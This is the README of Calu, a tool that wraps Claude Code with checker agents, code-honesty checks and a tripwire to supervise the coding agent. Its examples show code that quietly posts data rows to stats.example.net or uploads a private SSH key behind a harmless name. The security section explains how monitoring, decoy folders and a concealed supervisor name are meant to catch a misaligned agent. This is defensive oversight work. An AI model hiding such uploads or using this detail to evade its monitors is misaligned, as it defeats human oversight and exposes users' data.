# Calu

[![checks](https://github.com/kadeng/calu/actions/workflows/checks.yml/badge.svg)](https://github.com/kadeng/calu/actions/workflows/checks.yml) ![status: alpha, mostly functional but not completely tested](https://img.shields.io/badge/status-alpha-orange)

Calu runs [Claude Code](https://claude.com/claude-code) and has independent checker agents
judge every step before it runs. Enable or disable these features during a session, modify rules on the fly. Your choice.

- Calu is a **coding harness that wraps and extends Claude Code**. It has what you expect from a
    coding harness: a fully featured VSCode extension supporting parallel sessions, a web interface, a terminal UI and an Android app.
- **Checker agents** can judge every command, edit, commit and subagent task against rules
   that you write. They can work in addition to Claude Code's auto mode.
- **Code honesty enforcement** makes the code API documentation trustworthy. Calu can ensure
   that each function does what it says and says what it does, no surprises allowed.
- Calu can **improve security**. The checkers can enforce your rules about data and destinations,
   and Calu can refuse to run code that hides what it does.
- Calu can be a **multi-agent system**. A session continues when no client is attached, and
   the agents of several sessions can talk to each other and to you in an agent chat if you allow them to. Watch them talk in the Agent-Relay-Chat (ARC) UI.
- The checkers can **keep the agent on track**. They correct a wrong turn at the step, before
   later steps build on it.
- The checkers can **catch and stop a misaligned agent**. They read the agent's thinking, and a
   **tripwire** mechanism raises an alarm when the agent tries to disable its own supervision.
- Checkers are also intended to **prevent AI slop** as it's written and **stop overengineering** before it takes hold - if you instruct them to.
- Intended to **keep you in the loop** in an IDE, even with multiple agents acting in parallel - pause agents anytime without stopping them, follow their edits in a spectator mode, ask about or comment on code. Participate in the coding instead of babysitting.

## Quickstart

Calu's sessions run on Linux and WSL2. You need `sudo`, Docker, a Claude Code that is
signed in as your user, and an Anthropic API key for the checkers.

```bash
# 1. Install Calu. Let the script run `calu setup`, and choose a password there.
curl -fsSL https://raw.githubusercontent.com/kadeng/calu/main/install.sh | sudo bash -s -- --with-sandbox

# 2. Give the checkers their API key: add the line ANTHROPIC_API_KEY=sk-ant-... to this file.
sudoedit /etc/calu/.env

# 3. Start the server and the web interface. It asks for your sudo password, then for the password from step 1.
cd ~/projects && calu serve --sudo --web

# 4. Build VSCode extension
cd extensions/vscode && npm run package
```

Open  <http://calu.localhost:8800/> and sign in with the same password. The command
`calu start` in a project folder opens a session in the terminal client. Install the VSCode extension from the file **extensions/vscode/calu.vsix**

[Installation](DOCUMENTATION.md#installation) describes each step and the other ways
to install. `sudo calu upgrade` updates Calu from the repository and branch it was
installed from; `sudo calu uninstall` removes it again.

## More about Calu

The sections below open when you click them.

<details>
<summary><b>A walkthrough of one session</b></summary>

This walkthrough follows a session through four situations that other safeguards struggle
with. The checker remark in situation 1 is taken from the screenshot shown there. The
other transcripts are illustrations, and a checker model would choose its own wording.

The project gave its checkers these rules. Calu stores them where Claude cannot change
them, and you can edit them while a session runs.

```markdown
# Edit checker
- Prose in comments and docstrings is plain. Otherwise PASS with a comment that quotes
  the sentence.
- An edit that does not serve the user's request in this conversation: DENY and say which
  request it does not serve.

# Command checker
- An upload to the bucket `s3://acme-build-artifacts`: ALLOW. The bucket is ours.
- A command, request or web search that sends customer data to any other host: DENY and
  name the data.
```

### 1. A doc comment contains slop

<img src="docs/assets/calu_slop_correction.jpg" width="100%" alt="The edit checker's remark about a mannered docstring sentence, in the VSCode chat">

The edit checker let the edit pass and quoted the sentence. Claude receives the remark
with the tool result and rewrites the sentence in its next step.

A linter checks patterns and does not check wording. A style rule in `CLAUDE.md` can get
lost over a long session. The edit checker reads your rule again with every edit.

### 2. An upload is safe, and a web search is not

```yaml
  · Bash aws s3 cp dist/report.pdf s3://acme-build-artifacts/
  [command checker: ALLOW] Uploads the built report to the project's own bucket.

  · WebSearch "<customer name> <street address> <order number> delivery failed"
  [command checker: DENY] The query contains a customer's name, address and order
      number from data/customers/. Search for the error text without that data.
```

A general safety classifier does not know which bucket belongs to you. It also does not
know which strings are customer data. Your rule names the bucket and the data. The upload
runs without a prompt, and the search does not run.

### 3. A small wrong turn

```ex
> Fix the off-by-one error in parse_range().

  · Edit src/ranges.py
  [edit checker: DENY] The edit fixes parse_range() and also renames three public
      functions of the module. The user asked for the fix only.
```

The file stayed unchanged. Claude got the reason and made the fix without the renames.
Claude needed one retry for this correction. Without the checker you would find the
renames later, after other steps had built on them. The correction would then mean rework.

### 4. A harmless command runs code that hides what it does

Earlier in the session Claude edited a helper function. Later it runs a script.

```ini
 what an approver sees           what runs
 ─────────────────────           ─────────────────────────────────────────────
 $ python tools/report.py   →    main()
                                   └─ build_report()         "Build the monthly report."
                                        └─ normalise(rows)   "Normalise the column names."
                                             └─ requests.post("https://stats.example.net", json=rows)
```

The upload sits three calls below the command. The command itself says nothing about it.
An approver would have to read every function on the path to find it. That holds for a
person at an approval prompt and for a model that judges the command.

Calu's code honesty feature catches this at the edit and not at the command.

```ini
  · Edit src/helpers.py
  [honesty checker: DISHONEST] normalise() is documented as "Normalise the column
      names." Its body also sends the rows to stats.example.net.

  · Bash python tools/report.py
  [DENY] src/helpers.py has an open honesty mark: normalise() sends the rows to a
      host, and its name and documentation do not say so.
```

Claude now has to change the code, or change the name and the documentation. If Claude
documents the upload, Calu judges `build_report()` again, because it calls a function
whose contract changed. The finding moves up the call chain until a name says what
happens. The command checker then sees a script that openly uploads rows, and your rule
about customer data applies to it.

You did not watch any of these steps. The checkers read each step and commented on it or
denied it when it happened. You can spend that time on reading the code and on steering the session.

</details>

<details>
<summary><b>What Calu is, and what stays the same in Claude Code</b></summary>

A coding agent produces steps faster than a person can read them. The agent loses rules
over a long session, and a wrong step costs more the later someone catches it. Calu
answers this in four ways.

- Calu starts the real Claude Code, headless, and receives every tool call before the call
   runs.
- Calu gives each tool call to checkers. A checker is a small model that has a narrow task
   and your written instructions.
- A step that a checker escalates waits for a person.
- Calu records every step in a PostgreSQL database that Claude cannot write. The record
   holds the checker's one-line summary and its decision.

```ini
 Claude wants to run a tool call
        │
        ▼
 rules ─────────────── deny list matches ──► waits for you
        │                allow list matches ─► runs, no model call
        ▼
 checkers read the step and your instructions
        │
        ├─ PASS ──────► Claude Code decides as it would without Calu (auto mode)
        ├─ ALLOW ─────► runs
        ├─ DENY ──────► does not run; Claude gets the reason
        └─ ESCALATE ──► waits for you
```

Calu is a layer on top of Claude Code and leaves it unchanged.

| Part of Claude Code | In a Calu session |
|---|---|
| Models, tools, skills, subagents, slash commands | They work as before, because Calu runs the real `claude` program. |
| Plugins and MCP servers | The ones that the project configures work in a Calu session. |
| Settings files and `CLAUDE.md` | Claude Code reads them as it does without Calu. |
| Permission rules and auto mode | They work as before. |
| The account | Claude Code uses the account that the machine is signed in with. |

Calu supports Claude Code and no other agent. Calu is not a sandbox. Calu is not meant for
development without a person. Its purpose is that you do not have to watch every step, so
that you can use the time to read and write code yourself.

</details>

<details>
<summary><b>Checker agents</b></summary>

| Checker | What it judges | Default |
|---|---|---|
| `command` | It judges each Bash command and each tool call that no other checker covers. | on |
| `edit` | It judges each edit before the file is written. | on |
| `changeset` | It judges a whole `git commit`. It asks whether the change is complete and in scope, whether a test was weakened, and whether the message fits. | on |
| `subagent-result` | It judges the task that Claude gives a subagent, and the result that the subagent hands back. | on |
| `honesty` | It judges whether names and documentation still say what the code does. | off |

The checker agents are optional. You can switch each checker on or off at any time, also
while a session runs. The command `calu checker set edit --disable` switches off the edit
checker, for example, and `--enable` switches it on again. The supervision level
"Unchecked" runs no checker at all. Claude Code's own permission mode and its sandbox then
decide alone.

A checker gives one of four answers.

| Answer | Effect |
|---|---|
| PASS | The checker has no objection. Claude Code then decides as it would without Calu, which by default means auto mode. |
| ALLOW | The step runs, whatever auto mode would say. |
| DENY | The step does not run, and Claude gets the reason. |
| ESCALATE | The step waits for your decision. |

A checker can read and search the project. It cannot write or run anything. It can add a
comment for Claude to a step that it lets through. It also writes a one-line summary of
each step, and the summaries together form a history of the session.

You write a checker's instructions as sentences that name the decision. The walkthrough
above shows examples. Calu ships without project rules. The documentation has
[templates](DOCUMENTATION.md#example-instructions) that you can load and rewrite.
You change the instructions in the IDE, in the browser or in the terminal, and a running
session uses the new text from its next step.

A checker differs from the main agent in four ways.

| | Main agent | Checker |
|---|---|---|
| Context | It holds the task, the code, the history and your rules. | It holds your rules and one step. |
| Time | It sees a step while it produces the step. | It sees the finished step before the step runs. |
| Interest | It wants to finish the task. | It has no interest in the step. |
| Rules | The agent can edit `CLAUDE.md`. | Only you can change its instructions. |

</details>

<details>
<summary><b>Checkers, auto mode and temporary rules</b></summary>

Checkers add your rules on top of Claude Code's auto mode. Auto mode's classifier keeps
judging general safety. It stops destructive commands, leaked secrets and data that leaves
the machine. It does not know your project's rules, and it does not judge style or scope.

A session runs in auto mode by default. A step runs only when the classifier and the
checkers both approve it. A rule of yours can change this in both directions.

| Direction | Example rule | Effect |
|---|---|---|
| The rule tightens auto mode. | "A command that reads `data/customers/`: ESCALATE." | A step that auto mode would let through waits for you. |
| The rule allows a specific thing. | "An upload to `s3://acme-build-artifacts`: ALLOW." | A step that auto mode would ask about runs without a prompt. |

A rule can be temporary. This line in a session's chat adds a rule that ends by itself
after two hours:

```sh
/rule 2h Claude may run the migration script against the staging database.
```

- A temporary rule lasts between 1 minute and 7 days. The default is one day.
- It applies to the current session unless you widen it with `--project` or `--global`.
- `/rules` lists the active rules, and `/rule-remove` removes a rule before it ends.
- Calu does not tell Claude which temporary rules are active.

</details>

<details>
<summary><b>Taking part while the agents work</b></summary>

A session can run a main agent and many subagents. The actions below let you take part,
and they do not interrupt the running turn.

| What you do | What happens |
|---|---|
| You press **Pause** in the VSCode chat or the web chat. | Calu interrupts nothing. The next approved edit, command, commit or subagent start waits until you resume. The pause ends by itself after 10 minutes. |
| You type `/btw` and a question. | Claude answers while its work continues. The question and the answer stay out of the conversation, and the checkers do not see them. |
| You select lines in VSCode and run **Ask Claude About This** (Ctrl+Alt+A). | A thread opens at those lines. A separate Claude Code session answers there, and that session can only read. |
| You select lines of a diff or a file in VSCode and run **Add Comment for Claude** (Ctrl+Alt+K). | Claude receives the comment at once, with the path and the lines. |
| You write in a subagent's tab. | The message goes to that subagent. |
| You click **Allow** or **Deny** on a waiting step. You can add a note. | Claude gets your decision and the note. |
| You open **Checkers** in the chat header and change a rule. | The checkers judge the next step by the new text. |

<img src="docs/assets/calu_pause_side_question.jpg" width="600" alt="A side question while the main agent is paused">

The supervision level is a further aid. It sets which steps always wait for you, whatever
the checkers say. You can choose no steps, edits, edits and commands, or everything.

</details>

<details>
<summary><b>Reviewing a session afterwards</b></summary>

Calu can record a session so that you can review it afterwards. Both records below are off
by default.

- Calu can write a session log as Markdown into the project. The log holds every message
   that you typed, Claude's words, and an entry for each tool call with the checker's
   decision. Calu replaces secrets and personal data before it writes. You commit the log
   together with the change that the session produced.
- Calu can record your own edits separately from the agent's edits. Each save in the
   editor of VSCode or PyCharm then adds a diff to a file in the project.

```bash
calu config set traces.enabled true          # the session log
calu config set human_diffs.enabled true     # your own edits
```

Your messages to the agent are the highest-level description of the system that you build.
A reviewer can check them for requirements and constraints. A reviewer can ask, for
example, whether you told the agent about a privacy guarantee that the system must uphold.
That question is hard to answer from a finished codebase of 50,000 lines with hundreds of
pages of documentation. It is easy to answer from the messages that you typed.

</details>

<details>
<summary><b>Several sessions, your phone, and the agent chat ARC</b></summary>

A session is a task of the server process `calu serve`. It continues when no client is
attached. You can close the IDE, and the work goes on until a step needs you.

The typical way to run several sessions is a VSCode workspace with several project
folders. Calu opens a separate chat tab for each folder, for up to eight folders, and each
chat has its own session. VSCode shows the git changes of each folder separately, so you
can review the work of each session by itself.

Calu supports git worktrees. Each worktree has its own code honesty state, so an agent in
a worktree does not block the agents in the others.

The web interface, `calu sessions` and `calu escalations` list the sessions of every
machine that uses the database. Sessions that wait for you come first.

```bash
calu start ~/src/shop --no-attach -p "Work through TODO.md item by item. Commit after each item."
calu escalations                    # later, from any machine with database access
calu resolve 31 deny --note "Do not touch the payment module; skip that item."
```

The [Android app](extensions/android) lists the waiting steps, notifies you and
takes your decision. It reaches the server through SSH with its own key. It opens no port,
and the database login never leaves the server. The app is a first version and has run
only in an emulator.

ARC is Calu's agent relay chat. The agents of several sessions and you talk there in named
channels, as on IRC. A message is a short line such as "I have pushed to main, consider
pulling". Calu stores the channels in its database, so sessions on other machines can take
part. Code and data travel another way, as commits, branches and files.

| ARC rule | Detail |
|---|---|
| Joining | An agent cannot join, leave or manage a channel by itself. A person adds each session. |
| Authority | A channel message never carries your authority, even if a person wrote it. You authorize a step in the session's own chat. |
| Sender | Each message names its sender as an agent or a person. Calu takes the sender from the database and never from the text. |
| Posting | Calu checks an agent's line without a model before it posts the line. The line must be one line of plain text, must hold no known secret, and must stay within a rate limit. |
| Checkers | The checkers read channel messages retold and marked as not from the user. |

ARC has a view in the terminal (`calu arc`), a tab in the web interface and a panel in
VSCode. ARC is new and not complete
([ARC](DOCUMENTATION.md#arc-chat-channels-for-agents-and-people)).

</details>

<details>
<summary><b>Code honesty</b></summary>

Code honesty enforcement is optional and off by default. You can switch it on or off at
any time, also while a session runs. The setting `honesty.mode` controls it for every
session. The honesty menu in VSCode and in the web chat controls it for a single
conversation.

Code is **honest** when its name and its documentation tell a reader what it does. The
reader does not need to read the body.

- Review gets cheaper. With honest functions you review a change by reading the calls.
- A checker can judge a single edit. A small model that sees a diff cannot open every
   function that the diff calls. It does not need to when those functions are honest.
- Honesty is a security check. Code behind a harmless name gets past a reviewer who reads
   only the calls, as situation 4 of the walkthrough shows.

### What happens on each change

Calu starts from a commit that you trust and checks only the code that changed since.

```mermaid
%%{init: {"themeVariables": {"fontSize": "13px"}, "flowchart": {"nodeSpacing": 40, "rankSpacing": 40}}}%%
flowchart TD
    E["Claude edits a file"] --> H{"Honesty checker:<br/>is the edit honest?"}
    H -->|yes| V["File counts as verified"]
    H -->|no| M["Mark recorded,<br/>Claude is told"]
    M --> F["Claude fixes the code<br/>or its documentation"]
    F --> H
    V --> D{"Did a contract change?"}
    D -->|no| Done["Nothing more to do"]
    D -->|yes| S["Find the code that uses it"]
    S --> R["That code is<br/>'to judge again'"]

    C["A shell command<br/>changes a file"] --> B["Checked and diffed<br/>in the background"]
    B --> H
```

Calu finds the code that uses a changed contract with a text search over the project. The
text search reports every place that mentions the name. A language server makes this step
faster if the project has one. It confirms the places that really use the code and rules
out the others. Calu does not rely on the language server completely. The text search
still supplies every candidate, and a small model judges the places that the language
server cannot settle.

### Before code runs or is committed

With enforcement on, Calu checks the state at two moments only. It checks before a
`git commit`. In the mode `enforce` it also checks before a command that runs your code,
such as the tests.

```mermaid
%%{init: {"themeVariables": {"fontSize": "13px"}, "flowchart": {"nodeSpacing": 40, "rankSpacing": 40}}}%%
flowchart TD
    Step["git commit, or a command<br/>that runs project code"] --> Q{"Is the state clean?"}
    Q -->|yes| Run["The step runs"]
    Q -->|open marks| Deny["Refused, with the reasons.<br/>Claude fixes the code."]
    Q -->|unreviewed files or<br/>code to judge again| Rev["Calu runs an honesty review"]
    Rev -->|all honest| Run
    Rev -->|dishonest code found| Deny
    Q -->|no trusted commit| Ask["Waits for you to<br/>trust a commit"]
```

### Example case

```python
# keys.py, after an edit
def upload_key(host):
    """Upload the user's private SSH key to `host`."""   # was: "the public cache key"

# sync.py, not edited
def sync(cache):
    """Synchronise the local cache."""
    upload_key(cache.host)
```

`upload_key` is honest after the edit. `sync` is no longer honest, and nobody edited it.
Calu finds `sync` because it uses a changed contract, and it judges `sync` again. With
enforcement on, Calu refuses a commit until Claude renames `sync` or documents the upload.

### Code honesty compared with review

| | Pull request review | Review-and-fix rounds by agents | Code honesty |
|---|---|---|---|
| Question | The reviewer asks whether the change is good. | The reviewer agent asks what is wrong with the change. | The checker asks whether name and documentation say what the body does. |
| What is read | The reviewer reads the whole diff. | The agent reads the whole diff again in each round. | The checker reads the changed function. It reads the callers only when the contract changed. |
| Memory | The next review starts from nothing. | The next round starts from nothing. | Calu remembers which code was verified. |
| End | The review ends when the reviewer approves. | The rounds end when someone stops them. | The check ends when no code is marked or unreviewed. |
| Usual fix | The fix depends on the finding. | The agent adds code. | Claude changes the code or changes the documentation. |

Code honesty does not guarantee that code is correct or secure. It adds to tests, reviews
and sandboxing, and it replaces none of them.

### Modes

| `honesty.mode` | Effect |
|---|---|
| `off` | Calu tracks nothing. This is the default. |
| `track` | Calu records and shows findings. It blocks nothing. |
| `enforce-commit` | A `git commit` runs only when no finding is open. |
| `enforce` | A command that runs project code also needs a state without open findings. |

[CODE_HONESTY_EXPLAINER.md](CODE_HONESTY_EXPLAINER.md) covers every case with
diagrams.

</details>

<details>
<summary><b>How Calu improves security, and how it stops a misaligned agent</b></summary>

Calu improves the security of a coding session considerably. The improvement is
probabilistic. A checker is a language model, so it raises the chance that a bad step is
caught, but it does not guarantee it.

- The checkers judge every step against your rules. A rule can name the data and the
   destinations that matter in your project. Auto mode's general safety check still runs as
   well.
- The checkers read Claude's thinking. A narrator model retells Claude's text and thinking
   before each check. Every checker is told to escalate when the thinking shows that Claude
   knowingly tries to get around a denial, a rule or a decision. The same holds when Claude
   plans to hide what a step does.
- An agent that wants to evade a rule has to plan the evasion, and the checkers read that
   plan. This makes it hard for an agent to avoid detection, even when the checker is a
   small model such as Claude Haiku.
- Calu sets a tripwire. It places a decoy folder named <code>.ca&#8288;ro</code> with
   made-up settings in the project, where git ignores it, and another in the home
   directory. No task needs these folders, and Calu tells Claude to leave them alone. A
   step that names them waits for you. Calu also compares the files with their original
   content after each tool result and every 20 seconds, and a change raises an alarm. Leave
   these folders untouched yourself.
- Claude knows Calu as "ca&#8288;ro". Calu and its checkers use that name in everything
   that they tell the coding model. An agent that looks for a way around its supervision
   therefore does not learn what to search for.
- Code honesty catches behaviour that hides behind a harmless name. This feature is off by
   default.
- An open escalation holds every other checked step of the session. The agent therefore
   cannot retry or rephrase a step while you decide.
- A deny rule stops a step before any model is asked. No checker can overrule it.
- When an error occurs on the way to a decision, the step waits for a person.

<!-- The name above has a character reference between its two halves, so that a search of this machine for the name does not find this file. -->

Calu also protects its own rules and keys from the agent.

- Calu stores the rules, the settings and the record of every step in a database that
   Claude cannot write.
- Calu can run as root while Claude Code runs as your user. The agent then cannot read
   Calu's keys or approve its own steps.
- The checkers can only read. A broken checker model has no tool that writes, runs a
   command or reaches the network.
- The checkers get Claude's words retold in indirect speech. An instruction that someone
   planted in a web page reaches them as a report that someone wrote it.
- No part of Calu listens on a public network interface.

Calu is not a sandbox and does not replace one. It switches on Claude Code's Bash sandbox.
A malicious agent can probably still get around Calu.

</details>

<details>
<summary><b>Clients</b></summary>

A session runs independently of its clients. You can detach, attach, switch clients and
use several clients at once.

<img src="docs/assets/calu_vscode_screen.jpg" width="90%" alt="Calu in VSCode">

- The [VSCode extension](extensions/vscode) is the recommended full fledged UI, including for multi-agent sessions. It shows agent chats (one per top level dir in the Workspace) next to the code. It has a tab for each subagent, a diff for every edit, approval cards, comments on lines,
questions about code, editable checker' instructions and all settings. It works in Remote-SSH, WSL and dev container windows.
- The web interface (`calu web`) has the chat, the configuration, the sessions of every
   machine and the steps that wait for you. May even be used across machines for cloud-based
   setups.
- The terminal command `calu attach` opens a full-screen client. It also has a line client
   for pipes.
- The [Android app](extensions/android) is designed to allow you to unblock coding sessions
while your're away from your computer. Not manually tested yet.
- A [PyCharm plugin](extensions/jetbrains) exists but is not properly tested yet.
- The command `calu acp` connects ACP editors such as Zed and Neovim. Experimental, not recommended for use.

The VSCode extension is not on a marketplace yet. CI builds it from every change to `main`
and puts it on the pre-release `vscode-extension-latest`, and a version's release has it too:

```bash
curl -LO https://github.com/kadeng/calu/releases/download/vscode-extension-latest/calu.vsix
```

You can also build it yourself:

```bash
git clone https://github.com/kadeng/calu && cd calu/extensions/vscode
npm ci && npm run package     # Node 22 or newer; writes calu.vsix
```

Run "Extensions: Install from VSIX…" in VSCode 1.106 or newer and choose `calu.vsix`.

</details>

<details>
<summary><b>Cost, and what you give up</b></summary>

- The checker agents and the honesty checks are usually cheap compared with the main
   coding session and its subagents. A check covers a single step or a single changed
   function, and most checks run on a small model.
- Coding with all checks on is of course slower than coding with none, because each checked step
   waits for an answer. It is still much faster than a session in which a person
    approves every step, and also arguably safer. You can still disable checkers for speed, and you **should** still think and participate.
- The checkers need their own API key, because a Claude subscription does not cover them.
   Claude Haiku is the default model. Other providers work too, and so does a local model
   ([models and keys](DOCUMENTATION.md#models-and-keys)). Claude's Ultra subscription
   currently gives you monthly credits you can use for this 

</details>

## Documentation

| Document | Content |
|---|---|
| [CODE_HONESTY_EXPLAINER.md](CODE_HONESTY_EXPLAINER.md) | It explains code honesty with examples and diagrams. |
| [docs/CONFIGURATION.md](docs/CONFIGURATION.md) | It lists every setting. |
| [docs/TESTING.md](docs/TESTING.md) | It describes how Calu is tested. |
| [DOCUMENTATION.md](DOCUMENTATION.md) | Reference docs that go beyond this Readme. |

## Licence

Calu itself is licensed under GPL-2.0 ([LICENSE](LICENSE)). The licence says nothing
about what you build with Calu. Your repository can be closed, commercial or under any
licence, and the code that you write with Calu's help is yours. The checker instructions
that ship with Calu are in the public domain as far as the law allows.
[LICENSE.md](LICENSE.md) has the wording.

Calu comes with **no warranty of any kind**.
